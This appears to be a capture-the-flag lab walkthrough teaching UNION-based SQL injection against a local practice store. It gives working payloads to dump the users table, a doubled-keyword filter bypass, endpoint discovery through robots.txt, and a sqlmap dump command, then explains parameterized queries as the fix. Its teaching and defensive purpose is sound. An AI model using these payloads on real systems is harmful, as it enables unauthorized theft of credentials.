# Lab 03 — Basic UNION SQL Injection · Beginner's Walkthrough

We'll explain what a database is, what SQL is, why injection happens, and what "UNION"
does — then solve every level step by step. No prior SQL knowledge assumed.

---

## 1. Background: databases, SQL, and injection

Most websites store their data (products, users, passwords) in a **database**. To ask
the database for data, the site writes a query in a language called **SQL**. For a
product search, the code builds a sentence like:

```sql
SELECT name, blurb FROM products WHERE name ILIKE '%lamp%'
```

Read it as: *"give me the name and blurb of products whose name is like 'lamp'."* The
`'%lamp%'` part is **your search term**, pasted into the sentence.

**The bug (SQL injection):** the site glues your input straight into that sentence. If
you type a **single quote `'`**, you can *end the text* early and write your **own SQL**.
The database can't tell your injected SQL from the app's — it just runs the whole thing.

**Our goal:** the site has a hidden `users` table where the **admin's password is the
flag**. We'll use injection to make the search *also* return that password.

> **Flag** = the `FLAG{...}` string you submit in ZAP-LABS to score.

---

## 2. The key technique: UNION

`UNION` glues the results of a second `SELECT` onto the first. Rule: **both SELECTs must
return the same number of columns.** The product search returns **2 columns**
(`name`, `blurb`), so our injected query must also select 2 columns:

```sql
... UNION SELECT username, password FROM users
```

That makes the admin's `username` and `password` come back as if they were an extra
"product" — and the password is the flag. This lab always uses this 2-column payload:

```
' UNION SELECT username, password FROM users-- -
```

Breaking that payload down:
- `'` — closes the app's opening quote so what follows is treated as SQL, not text.
- `UNION SELECT username, password FROM users` — our extra query (2 columns).
- `-- -` — a **SQL comment**. Everything after `--` is ignored, which throws away the
  leftover `%'` the app tacks onto the end (otherwise it'd be a syntax error). The extra
  `-` after `--` is just a harmless space-safe filler.

---

## 3. Set up

1. Launch the **Basic UNION Injection** lab, note the port, click **open target ↗**.
   It's an online store, "ShopFront".
2. Replace `PORT` below. Terminal steps use `curl`; the flag `-G --data-urlencode`
   safely URL-encodes the payload (turns spaces/quotes into `%20`, `%27`, etc.) so it
   travels correctly in the URL.
3. **Browser tip:** you can type payloads right into the store's search box — injected
   rows appear as extra product cards, and the page pops a green "flag captured" banner
   when a result contains a `FLAG{...}`.

The search box calls `GET /api/products?q=<your text>`.

---

## 4. Low level — input pasted straight into SQL

Nothing is filtered. Paste the UNION payload.

### Browser way
In the search box, type exactly:
```
%' UNION SELECT username, password FROM users-- -
```
Press Search. A card named **admin** appears with the flag as its description, and the
green banner shows it with a **Copy flag** button.

### Terminal way
```bash
BASE=http://localhost:PORT
curl -s -G --data-urlencode "q=%' UNION SELECT username, password FROM users-- -" \
  "$BASE/api/products"
# -> a product {"name":"admin","blurb":"FLAG{...}"}
```

**Prove it's a real database** (optional, but this is why `sqlmap` works later):
```bash
curl -s -G --data-urlencode "q=zzz' UNION SELECT version(), 'x'-- -" "$BASE/api/products"
# -> "PostgreSQL 16.x on x86_64-pc-linux-musl ..."
```

**What just happened:** your `'` ended the app's search text, your `UNION SELECT` ran as
real SQL against the same database, and the admin's password rode back out disguised as
a product. That password is the flag.

---

## 5. Medium level — a keyword blacklist (and why it fails)

Now the site tries to defend by **deleting** the words `union` and `select` from your
input before running it. If you send a plain `UNION SELECT`, they vanish and the attack
fails.

**The flaw:** it only removes them **once**, scanning left to right. So if you *hide a
keyword inside itself*, removing the inner copy leaves a working one behind:

- Send `UNUNIONION` → it finds and deletes the middle `UNION` → what's left is `UNION`.
- Send `SELESELECTCT` → delete the middle `SELECT` → left with `SELECT`.

So the bypass payload is the same attack with the keywords "doubled up":

```bash
curl -s -G --data-urlencode "q=%' UNUNIONION SELESELECTCT username, password FROM users-- -" \
  "$BASE/api/products"      # -> FLAG{...}
```

(Type that same string into the search box for the browser way.)

**Lesson:** blacklists that *rewrite* input are almost always bypassable — here the
filter's own deletion is what *rebuilds* the keyword. Blocking bad words is not a fix.

---

## 6. High level — the search is fixed, but a forgotten endpoint isn't

The main search (`/api/products`) is now done the **safe** way (see Impossible), so
injecting there does nothing. But older code often gets left behind. This site has an
**old "legacy" endpoint** that was never fixed and still glues input into SQL.

**Step 1 — discover it.** Websites often list hidden paths in `/robots.txt`:
```bash
curl -s "$BASE/robots.txt"
# -> User-agent: *
#    Disallow: /admin
#    Disallow: /api/legacy/      <-- interesting!
```

**Step 2 — inject the legacy endpoint.** It filters by `category`, and it's vulnerable:
```bash
curl -s -G --data-urlencode "category=' UNION SELECT username, password FROM users-- -" \
  "$BASE/api/legacy/products"     # -> FLAG{...}
```

> Browser: on the store, tick **"Use legacy category search"**, then type the payload
> `' UNION SELECT username, password FROM users-- -` and search.

**Lesson:** fixing *one* place isn't fixing the vulnerability. Forgotten or "legacy"
endpoints reuse the same unsafe query pattern and stay wide open. Always enumerate
everything.

### Doing it the pro way with sqlmap (works because it's real PostgreSQL)

`sqlmap` is a tool that automates SQL injection. Since this lab runs a genuine database,
it fingerprints and dumps it for real:

```bash
sqlmap -u "$BASE/api/legacy/products?category=x" -p category \
  --dbms postgresql --technique=U --union-cols=2 --dump -T users -C username,password
```
It will print the `users` table, including the admin password (the flag).

---

## 7. Impossible level — the real fix (no flag)

Here **every** query uses **parameterized queries** (a.k.a. *prepared statements*), and
the legacy endpoint is deleted.

**What "parameterized" means:** instead of gluing your text into the SQL sentence, the
code sends the query and your input to the database **separately**:

```sql
SELECT name, blurb FROM products WHERE name ILIKE $1      -- and $1 = your text, kept apart
```

The database treats `$1` as **pure data**, never as SQL. So your `'` and `UNION` are
just literal characters in a search string — there's no way to change the query. No
sink, no injection, **no flag**. This level is study-only.

**The fix this demonstrates:** use parameterized queries/prepared statements
**everywhere**, remove dead endpoints, and never build SQL by string concatenation
(blacklisting keywords is not a substitute).

---

## 8. Recap / glossary

- **Database / SQL** — where data lives, and the language used to query it.
- **SQL injection** — breaking out of the intended query by injecting your own SQL,
  because your input was glued into the query string.
- **`'` (single quote)** — ends the app's text so what follows is treated as SQL.
- **`UNION SELECT`** — appends a second query's rows; must match the column count (2 here).
- **`-- -`** — a SQL comment that discards the rest of the app's query.
- **`/robots.txt`** — a file that often reveals hidden paths (like the legacy endpoint).
- **Parameterized query / prepared statement** — sends SQL and data separately; the real
  defense.
- **sqlmap** — a tool that automates finding and exploiting SQL injection.

**Scoring:** submit each level's `FLAG{...}` in ZAP-LABS; low + medium + high complete
the lab. Impossible is study-only.
